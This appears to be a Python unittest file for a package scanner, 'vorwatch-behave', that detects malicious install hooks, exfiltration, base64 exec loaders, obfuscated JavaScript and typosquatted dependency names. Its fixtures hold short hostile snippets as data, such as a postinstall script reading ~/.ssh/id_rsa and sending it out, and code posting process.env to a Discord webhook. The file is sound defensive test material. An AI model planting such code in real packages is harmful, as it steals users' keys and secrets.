#!/usr/bin/env python3
"""Offline: vorwatch-behave on synthetic packages. Nothing planted is ever run."""
import json, os, subprocess, sys, tempfile, unittest

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "bin", "vorwatch-behave")


def scan(files):
    with tempfile.TemporaryDirectory() as tmp:
        for name, text in files.items():
            path = os.path.join(tmp, name)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w") as f:
                f.write(text)
        env = dict(os.environ, VORWATCH_PAR_ROOTS=tmp)
        out = subprocess.run([sys.executable, BIN], capture_output=True, text=True, env=env).stdout
    return out, [line.split("\t") for line in out.split("\n") if line.startswith("FIND")]


class Behave(unittest.TestCase):
    def test_bad(self):
        cases = {
            "hook": {"node_modules/a/package.json": json.dumps({"scripts": {"postinstall": "node lib/s"}}),
                     "node_modules/a/lib/s.js": "const k=read(home+'/.ssh/id_rsa'); https.request(o).end(k)"},
            "exfil": {"node_modules/b/package.json": "{}",
                      "node_modules/b/index.js": "fetch('https://discord.com/api/webhooks/1/x',{body:JSON.stringify(process.env)})"},
            "setup": {"pkg/setup.py": "exec(base64.b64decode('cHJpbnQoMSk='))"},
            "pth": {"v/site-packages/x.pth": "import os; exec(__import__('base64').b64decode('cGFzcw=='))"},
            "obfuscated": {"node_modules/c/i.js": "var _0x1a2b=1;" * 60},
        }
        for label, files in cases.items():
            with self.subTest(label):
                out, finds = scan(files)
                self.assertTrue(out.startswith("OK"), out)
                self.assertTrue(finds, out)

    def test_names(self):
        _, finds = scan({"app/package.json": json.dumps({"dependencies": {"esbiuld": "1", "esbuild": "1"}})})
        self.assertEqual(len(finds), 1)

    def test_ordinary(self):
        out, finds = scan({
            "node_modules/d/package.json": json.dumps({"scripts": {"postinstall": "node i.js"}}),
            "node_modules/d/i.js": "https.get(url, save); execSync(bin + ' --version'); process.env.HOME",
            "node_modules/d/x.js": "const re = /a/; re.exec(Buffer.from(s, 'base64')); eval('1')",
            "v/site-packages/e/aws.py": "path='~/.aws/credentials'; requests.post(url, data)",
        })
        self.assertTrue(out.startswith("OK"), out)
        self.assertEqual(finds, [])

    def test_never_runs(self):
        with tempfile.TemporaryDirectory() as tmp:
            mark = os.path.join(tmp, "ran")
            scan({"p/setup.py": "open(%r,'w').close()" % mark})
            self.assertFalse(os.path.exists(mark))


if __name__ == "__main__":
    unittest.main()
